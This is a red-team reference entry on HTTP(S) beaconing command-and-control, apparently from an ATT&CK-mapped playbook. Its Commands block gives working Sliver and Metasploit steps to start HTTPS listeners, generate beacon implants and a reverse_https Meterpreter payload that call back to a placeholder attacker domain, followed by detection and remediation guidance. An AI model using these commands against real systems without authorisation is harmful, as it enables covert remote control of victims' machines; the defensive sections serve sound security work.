---
id: COMM-HTTP-S-BEACONING-C2-CHANNEL
title: "HTTP(S) Beaconing C2 Channel"
category: command-and-control
attack: ["T1071.001", "T1573.002", "T1132.001"]
platforms: ["windows", "linux", "network", "web"]
tags: ["https", "beacon", "jitter", "tls"]
tools: ["sliver", "havoc", "metasploit"]
risk: medium
---
# HTTP(S) Beaconing C2 Channel

> **ATT&CK:** T1071.001, T1573.002, T1132.001 · **Category:** Command & Control · **Platforms:** windows, linux, network, web · **OPSEC risk:** medium

## Overview

HTTP(S) beaconing is the default C2 transport in most engagements because web traffic is ubiquitous and usually allowed outbound. The implant 'beacons' on an interval (plus random jitter), polling the team server for tasks over GET requests and returning output over POSTs, with the body encrypted/encoded so only metadata is visible on the wire. Operators tune the interval, jitter, URIs, and headers (malleable C2 profiles) so the traffic imitates legitimate web browsing or API calls, trading interactivity for stealth.

## Commands

```bash
# Sliver: start an HTTPS listener (bring your own cert with --cert/--key, or let it self-sign).
https --domain <DOMAIN> --lport 443
# Sliver: generate an HTTPS beacon with high jitter so check-ins are not evenly spaced.
generate beacon --http https://<DOMAIN> --seconds 300 --jitter 120 --os windows --save /tmp/
# Metasploit: build an HTTPS (TLS-wrapped) staged payload as a low-cost HTTP(S) C2 example.
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<LHOST> LPORT=443 -f exe -o beacon.exe
# Start the matching HTTPS handler as a background job.
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_https; set LHOST <LHOST>; set LPORT 443; set ExitOnSession false; exploit -j"
# Validate the listener/redirector responds only to the expected URI/headers before dropping a payload.
curl -sk https://<DOMAIN>/<C2-URI> -A '<USER-AGENT>' -H 'Host: <DOMAIN>'
```

## Detection & OPSEC

Even with TLS hiding the payload, metadata betrays beacons. SOCs hunt for regular inter-arrival timing to a single host (beacon analysis in Zeek/RITA/NDR), rare or hardcoded User-Agent strings, uncommon request URIs, requests to newly-registered/uncategorized domains, and TLS anomalies (self-signed certs, mismatched SNI vs. Host header, static JA3/JA3S). Proxy logs (Zeek http.log/ssl.log, Squid, Zscaler) reveal clients that make periodic requests but never render full web sessions (no referrer chains, no image/CSS fetches). On the host, an unexpected process (e.g., rundll32.exe, a signed-LOLBin, or an unsigned binary) initiating outbound web traffic is anomalous (Sysmon Event ID 3). Byte-count symmetry and small, consistent GET/POST sizes further distinguish C2 polling from real browsing.

## Remediation

Route all web egress through an authenticated, logging forward proxy and deny direct outbound 443. Perform TLS interception where legally/operationally permitted and inspect certificate chains; alert on self-signed certs and SNI/Host mismatches. Block or sandbox traffic to newly-registered and uncategorized domains and maintain destination categorization. Deploy automated beacon-detection analytics on proxy/Zeek data to flag low-variance periodic connections, and build User-Agent allowlists. Pair with EDR on endpoints to attribute the outbound flow to a suspicious process and to catch in-memory implants; alert when non-browser processes originate sustained HTTPS to a single uncategorized host.

## References

- https://attack.mitre.org/techniques/T1071/001/
- https://attack.mitre.org/techniques/T1573/002/
- https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding

